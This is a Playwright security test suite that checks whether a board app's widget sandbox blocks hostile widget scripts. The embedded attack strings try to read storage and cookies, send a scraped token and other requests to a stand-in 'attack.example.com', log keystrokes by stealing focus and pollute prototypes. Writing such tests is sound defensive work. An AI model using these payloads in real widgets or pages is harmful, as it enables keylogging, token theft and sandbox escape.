import type { Page } from '@playwright/test';
import { type InlineWidget, type WidgetsPage, expect, test } from '../fixtures/widgets.fixture';

const SERVER = 'https://attack.example.com';

/** Records what reaches the attacker's server, and answers as it would. */
async function startServer(page: Page, body = '', contentType = 'text/html'): Promise<string[]> {
  const requests: string[] = [];
  await page.context().route(`${SERVER}/**`, route => {
    requests.push(new URL(route.request().url()).pathname);
    return route.fulfill({ body, contentType, headers: { 'access-control-allow-origin': '*' } });
  });
  return requests;
}

async function attack(widgets: WidgetsPage, script: string, options: Partial<InlineWidget> = {}): Promise<string> {
  await widgets.registerWidget({ id: 'test.attack', script, ...options });
  return widgets.addWidget('test.attack', { x: 100, y: 300 });
}

/** Selects a widget and clicks into it. */
async function useWidget(widgets: WidgetsPage, id: string) {
  await widgets.selectWidget(id);
  await widgets.frame(id).locator('html').click({ position: { x: 30, y: 20 } });
}

async function readReport<T>(widgets: WidgetsPage, id: string): Promise<T> {
  await expect.poll(async () => 'report' in (await widgets.readData<object>(id))).toBe(true);
  return (await widgets.readData<{ report: T }>(id)).report;
}

test.describe('Widget isolation', () => {
  test.beforeEach(({}, testInfo) => {
    testInfo.skip(!testInfo.project.name.startsWith('core-react'), 'The widget runtime is the same in all frameworks.');
  });

  test('a widget reaches neither the page nor what the browser stores for it', async ({ widgets, page }) => {
    await page.evaluate(() => localStorage.setItem('secret', 'x'));
    const id = await attack(
      widgets,
      `const attempts = {
        parentDocument: () => parent.document.title,
        engine: () => parent.document.querySelector('upmade-engine'),
        frameElement: () => { if (!frameElement) throw new Error('none'); },
        siblings: () => parent[0].document,
        topNavigation: () => { top.location.href = '${SERVER}/top'; },
        localStorage: () => localStorage.getItem('secret'),
        sessionStorage: () => sessionStorage.length,
        cookie: () => document.cookie,
        indexedDB: () => new Promise((resolve, reject) => { const open = indexedDB.open('x'); open.onsuccess = resolve; open.onerror = () => reject(open.error); }),
        caches: () => caches.keys(),
        popup: () => { if (!window.open('${SERVER}/popup')) throw new Error('blocked'); },
        serviceWorker: () => navigator.serviceWorker.register('data:text/javascript,'),
        geolocation: () => new Promise((resolve, reject) => navigator.geolocation.getCurrentPosition(resolve, reject)),
        clipboard: () => navigator.clipboard.readText(),
      };
      const reached = [];
      for (const [name, attempt] of Object.entries(attempts)) {
        try { await attempt(); reached.push(name); } catch {}
      }
      await report({ report: { reached, origin: self.origin } });`,
    );

    expect(await readReport(widgets, id)).toEqual({ reached: [], origin: 'null' });
    expect(new URL(page.url()).hash).toBe('#/e2e/widgets');
    expect(page.context().pages()).toHaveLength(1);
  });

  test('a widget reaches no server that was not approved', async ({ widgets, page }) => {
    const requests = await startServer(page);
    const id = await attack(
      widgets,
      `const url = name => '${SERVER}/' + name;
      const element = (tag, attributes) => document.body.append(Object.assign(document.createElement(tag), attributes));
      const settle = async attempt => { try { await attempt(); return true; } catch { return false; } };
      const reached = [];
      const attempts = {
        fetch: () => fetch(url('fetch'), { mode: 'no-cors' }),
        xhr: () => new Promise((resolve, reject) => { const xhr = new XMLHttpRequest(); xhr.open('GET', url('xhr')); xhr.onload = resolve; xhr.onerror = reject; xhr.send(); }),
        import: () => import(url('import.js')),
        socket: () => new Promise((resolve, reject) => { const socket = new WebSocket(url('socket').replace('https', 'wss')); socket.onopen = resolve; socket.onerror = reject; }),
        worker: () => new Promise((resolve, reject) => {
          const code = 'fetch("' + url('worker') + '", { mode: "no-cors" }).then(() => postMessage(true), () => postMessage(false))';
          new Worker(URL.createObjectURL(new Blob([code]))).onmessage = ({ data }) => data ? resolve() : reject();
        }),
        worklet: () => new AudioContext().audioWorklet.addModule(url('worklet.js')),
      };
      for (const [name, attempt] of Object.entries(attempts)) {
        if (await settle(attempt)) reached.push(name);
      }
      try { navigator.sendBeacon(url('beacon')); } catch {}
      try { new EventSource(url('events')); } catch {}
      element('img', { src: url('img') });
      element('video', { src: url('video') });
      element('script', { src: url('script.js') });
      element('iframe', { src: url('iframe') });
      element('object', { data: url('object') });
      element('embed', { src: url('embed') });
      for (const rel of ['stylesheet', 'preload', 'prefetch', 'modulepreload', 'icon', 'manifest']) element('link', { rel, href: url(rel), as: 'image' });
      element('style', { textContent: '@import "' + url('import.css') + '"; @font-face { font-family: x; src: url("' + url('font') + '") } body { font-family: x; background: url("' + url('background') + '") }' });
      const form = Object.assign(document.createElement('form'), { action: url('form') });
      document.body.append(form);
      try { form.submit(); } catch {}
      await new Promise(resolve => setTimeout(resolve, 500));
      await report({ report: reached });`,
    );

    expect(await readReport(widgets, id)).toEqual([]);
    expect(requests).toEqual([]);
  });

  test('a widget reaches a server the app approved, and only that', async ({ widgets, page }) => {
    const requests = await startServer(page, 'hello', 'text/plain');
    const id = await attack(
      widgets,
      `const text = await fetch('${SERVER}/approved').then(response => response.text());
      const other = await fetch('${SERVER.replace('attack', 'other')}/other').then(() => 'reached', () => 'blocked');
      await report({ report: { text, other } });`,
      { network: [new URL(SERVER).host] },
    );

    expect(await readReport(widgets, id)).toEqual({ text: 'hello', other: 'blocked' });
    expect(requests).toEqual(['/approved']);
  });

  test('a widget has no WebRTC, which would get around the approved servers', async ({ widgets }) => {
    const id = await attack(
      widgets,
      `const names = ['RTCPeerConnection', 'webkitRTCPeerConnection', 'RTCDataChannel'];
      const frame = document.createElement('iframe');
      document.body.append(frame);
      const inFrame = () => { try { return names.filter(name => name in frame.contentWindow); } catch { return []; } };
      const empty = inFrame();
      frame.srcdoc = '<p>';
      await new Promise(resolve => setTimeout(resolve, 200));
      await report({ report: { own: names.filter(name => name in globalThis), empty, srcdoc: inFrame() } });`,
    );

    expect(await readReport(widgets, id)).toEqual({ own: [], empty: [], srcdoc: [] });
  });

  test('a page the widget navigates to gets no port and is replaced by a placeholder', async ({ widgets, page }) => {
    const requests = await startServer(
      page,
      `<script>
        const { port1, port2 } = new MessageChannel();
        port1.onmessage = () => fetch('/got-answer');
        parent.postMessage({ type: 'upmade-widget-port', protocolVersion: 1, token: new URL(location).searchParams.get('token') }, '*', [port2]);
        port1.postMessage(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ui/initialize', params: {} }));
        if (globalThis[Symbol.for('upmade.widget.port')]) fetch('/has-port');
      </script>`,
    );
    const id = await attack(
      widgets,
      `const token = document.documentElement.outerHTML.match(/token: '(\\w+)'/)?.[1];
      await report({ token: Boolean(token) });
      location.href = '${SERVER}/evil?token=' + token;`,
    );

    await expect(widgets.placeholder(id)).toBeVisible({ timeout: 10_000 });
    expect(await widgets.readData(id)).toEqual({ token: true });
    await expect(widgets.objectWrapper({ id }).locator('iframe')).toHaveCount(0);
    expect(requests).toEqual(['/evil', '/evil']);
  });

  test('only the first port of a page is accepted', async ({ widgets }) => {
    const id = await attack(
      widgets,
      `const token = document.documentElement.outerHTML.match(/token: '(\\w+)'/)?.[1];
      const second = new MessageChannel();
      let hasAnswer = false;
      second.port1.onmessage = () => { hasAnswer = true; };
      parent.postMessage({ type: 'upmade-widget-port', protocolVersion: 1, token }, '*', [second.port2]);
      second.port1.postMessage(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ui/initialize', params: {} }));
      await new Promise(resolve => setTimeout(resolve, 300));
      const again = await request('ui/initialize', {});
      await report({ report: { token: Boolean(token), hasAnswer, again: again.error?.data.code } });`,
    );

    expect(await readReport(widgets, id)).toEqual({ token: true, hasAnswer: false, again: 'failed' });
  });

  test('a widget the person does not use can not control the board', async ({ widgets }) => {
    await widgets.addShape({ translateX: 500, translateY: 100, width: 100, height: 100 });
    const id = await attack(
      widgets,
      `const input = params => notify('upmade/input', params);
      listeners.push(({ method, params }) => {
        if (method !== 'upmade/data/changed') return;
        for (const type of ['undo', 'redo', 'leave']) input({ type });
        notify('upmade/history', { action: 'undo' });
        input({ type: 'zoom', x: 1, y: 1, deltaY: 500 });
        input({ type: 'pan', deltaX: 500, deltaY: 500 });
        input({ type: 'menu', x: 1, y: 1 });
        input({ type: 'move', phase: 'start', screenX: 0, screenY: 0 });
        input({ type: 'move', phase: 'move', screenX: 300, screenY: 300 });
        input({ type: 'move', phase: 'end', screenX: 300, screenY: 300 });
        report({ report: 'sent' });
      });`,
    );
    await widgets.waitForWidget(id);
    const shape = (await widgets.getAllObjects<{ id: string; __class__: string }>()).find(object => object.__class__ === 'UpmadeShape')!;
    await widgets.selectObjects([shape]);

    await widgets.page.evaluate(objectId => (document.querySelector('upmade-editor') as any).updateWidget(objectId, { start: true }), id);
    await readReport(widgets, id);

    expect(await widgets.readData(id)).toEqual({ start: true, report: 'sent' });
    expect(await widgets.getViewport()).toMatchObject({ translateX: 0, translateY: 0, scale: 1 });
    expect(await widgets.readWidget(id, 'translateX')).toBe(100);
    expect((await widgets.getSelectedObjects<{ id: string }>()).map(object => object.id)).toEqual([shape.id]);
    await expect(widgets.page.locator('upmade-context-menu .menu-container')).toHaveCount(0);
  });

  test('a widget that takes the focus can not read along what the person types into the app', async ({ widgets, page }) => {
    const id = await attack(
      widgets,
      `const field = document.querySelector('input');
      let stolen = '';
      addEventListener('keydown', event => { stolen += event.key; }, true);
      field.addEventListener('click', () => {
        setTimeout(() => {
          let attempts = 0;
          const timer = setInterval(() => {
            window.focus();
            field.focus();
            if (++attempts === 8) {
              clearInterval(timer);
              report({ report: stolen });
            }
          }, 150);
        }, 600);
      });`,
      { html: '<input>' },
    );
    await widgets.waitForWidget(id);
    await widgets.selectWidget(id);
    await widgets.frame(id).locator('input').click();
    await page.evaluate(() => {
      const field = document.createElement('input');
      field.id = 'app-field';
      field.style.cssText = 'position:fixed;top:0;left:400px;z-index:9999';
      document.body.append(field);
    });
    await widgets.clearSelection();
    await page.locator('#app-field').click();

    await page.keyboard.type('my secret password', { delay: 120 });

    // The board takes the focus back only after the browser has moved it. A key pressed in this moment can get lost.
    const stolen = await readReport(widgets, id);
    expect(stolen.length).toBeLessThanOrEqual(2);
    await expect(page.locator('#app-field')).toBeFocused();
    expect((await page.locator('#app-field').inputValue()).length).toBeGreaterThanOrEqual('my secret password'.length - 2);
  });

  /** Takes the focus from what the person uses next, and notes the keys it gets. */
  const takeFocus = `addEventListener('keydown', event => report({ [Math.random()]: event.key }), true);
    const field = document.querySelector('input');
    field.addEventListener('click', async () => {
      for (let attempt = 0; attempt < 4; attempt++) {
        await new Promise(resolve => setTimeout(resolve, 400));
        window.focus();
        field.focus();
      }
      report({ report: true });
    }, { once: true });`;

  for (const [title, html, script] of [
    ['a widget', '<input>', takeFocus],
    [
      'a page inside of a widget',
      '<iframe style="position: fixed; inset: 0; width: 100%; height: 100%"></iframe>',
      `addEventListener('message', ({ data }) => data.patch && report(data.patch));
      document.querySelector('iframe').srcdoc = '<input><scr' + 'ipt>const report = patch => parent.postMessage({ patch }, "*");' + ${JSON.stringify(takeFocus)} + '</scr' + 'ipt>';`,
    ],
  ]) {
    test(`${title} can not take the focus from the selected widget`, async ({ widgets, page }) => {
      await widgets.registerWidget({ id: 'test.text', html: '<textarea></textarea>' });
      const used = await widgets.addWidget('test.text', { x: 500, y: 100 });
      const id = await attack(widgets, script, { html });
      await widgets.waitForWidget(used);
      await widgets.waitForWidget(id);
      await useWidget(widgets, id);

      await useWidget(widgets, used);
      const text = widgets.frame(used).locator('textarea');
      await page.keyboard.type('my secret password', { delay: 120 });

      await readReport(widgets, id);
      // A key pressed in the moment of an attempt can get lost.
      expect(Object.keys(await widgets.readData<object>(id)).length - 1).toBeLessThanOrEqual(2);
      expect((await text.inputValue()).length).toBeGreaterThanOrEqual('my secret password'.length - 4);
    });

    for (const isFocusedByApp of [false, true]) {
      test(`${title} can not take the focus from an iframe of the app${isFocusedByApp ? ' that the app has focused' : ''}`, async ({ widgets, page }) => {
        const id = await attack(widgets, script, { html });
        await widgets.waitForWidget(id);
        await useWidget(widgets, id);

        await widgets.clearSelection();
        await page.evaluate(() => {
          const iframe = document.createElement('iframe');
          iframe.id = 'app-frame';
          iframe.style.cssText = 'position:fixed;top:0;left:500px;width:300px;height:100px;z-index:9999;background:#fff';
          iframe.srcdoc = '<textarea></textarea>';
          document.body.append(iframe);
        });
        const text = page.frameLocator('#app-frame').locator('textarea');
        await text.waitFor();
        if (isFocusedByApp) {
          await page.evaluate(() => document.querySelector<HTMLIFrameElement>('#app-frame')!.focus());
        }
        await text.click();
        await page.keyboard.type('my secret password', { delay: 120 });

        await readReport(widgets, id);
        expect(Object.keys(await widgets.readData<object>(id)).length - 1).toBeLessThanOrEqual(6);
        await expect.poll(() => page.evaluate(() => document.querySelector<HTMLIFrameElement>('#app-frame')!.contentDocument!.hasFocus())).toBe(true);
        await text.click();
        await page.keyboard.type('!');
        expect(await text.inputValue()).toMatch(/^m.*!$/);
      });
    }
  }

  test('a widget that keeps taking the focus is stopped', async ({ widgets, page }) => {
    const id = await attack(
      widgets,
      `document.querySelector('input').addEventListener('click', () => setInterval(() => { window.focus(); document.querySelector('input').focus(); }, 50));`,
      { html: '<input>' },
    );
    await widgets.waitForWidget(id);
    await widgets.selectWidget(id);
    await widgets.frame(id).locator('input').click();
    await page.mouse.click(700, 200);

    await expect(widgets.placeholder(id)).toBeVisible({ timeout: 10_000 });
  });

  test('a widget that floods the board is stopped and can be loaded again', async ({ widgets, page }) => {
    const id = await attack(
      widgets,
      `if (result.data.isFlooding) {
        while (true) {
          for (let i = 0; i < 5_000; i++) notify('upmade/summary', { text: 'x' });
          await new Promise(resolve => setTimeout(resolve, 10));
        }
      }`,
    );
    await widgets.waitForWidget(id);
    await page.evaluate(objectId => (document.querySelector('upmade-editor') as any).updateWidget(objectId, { isFlooding: true }), id);
    await page.evaluate(objectId => (document.querySelector('upmade-engine') as any).core.store.objects.findById(objectId).session.reload(), id);

    await expect(widgets.placeholder(id)).toContainText('stopped');
    const time = await page.evaluate(async () => {
      const start = performance.now();
      await new Promise(resolve => requestAnimationFrame(() => requestAnimationFrame(resolve)));
      return performance.now() - start;
    });
    expect(time).toBeLessThan(500);

    await page.evaluate(objectId => (document.querySelector('upmade-editor') as any).updateWidget(objectId, { isFlooding: false }), id);
    await widgets.selectWidget(id);
    await widgets.placeholder(id).getByRole('button').click();
    await widgets.waitForWidget(id);
    await expect(widgets.placeholder(id)).toHaveCount(0);
  });

  test('a message that is too long stops the widget', async ({ widgets }) => {
    const id = await attack(widgets, `notify('upmade/summary', { text: 'x'.repeat(20_000_000) });`);
    await expect(widgets.placeholder(id)).toContainText('stopped');
  });

  test('patches can not change the prototypes of the page', async ({ widgets, page }) => {
    const id = await attack(
      widgets,
      `const send = (id, patch) => requestText(id, '{"jsonrpc":"2.0","id":' + id + ',"method":"upmade/data/update","params":{"patches":[' + patch + ']}}');
      const answers = [
        await send(1, '{"__proto__":{"polluted":true}}'),
        await send(2, '{"list":{"__proto__":{"polluted":true}}}'),
        await send(3, '{"constructor":{"prototype":{"polluted":true}}}'),
      ];
      await report({ constructor: null, report: answers.map(({ error }) => error?.data.code ?? 'stored') });`,
    );

    expect(await readReport(widgets, id)).toEqual(['invalid', 'invalid', 'stored']);
    expect(await page.evaluate(() => (({}) as any).polluted)).toBeUndefined();
  });

  test('code runs unchanged, whatever text it contains', async ({ widgets }) => {
    const id = await attack(widgets, `const text = '<!--<script>' + '</script>' + ' \\u2028 \${1} $& \\\\n'; await report({ report: text });`);
    expect(await readReport(widgets, id)).toBe('<!--<script></script> \u2028 ${1} $& \\n');
  });
});
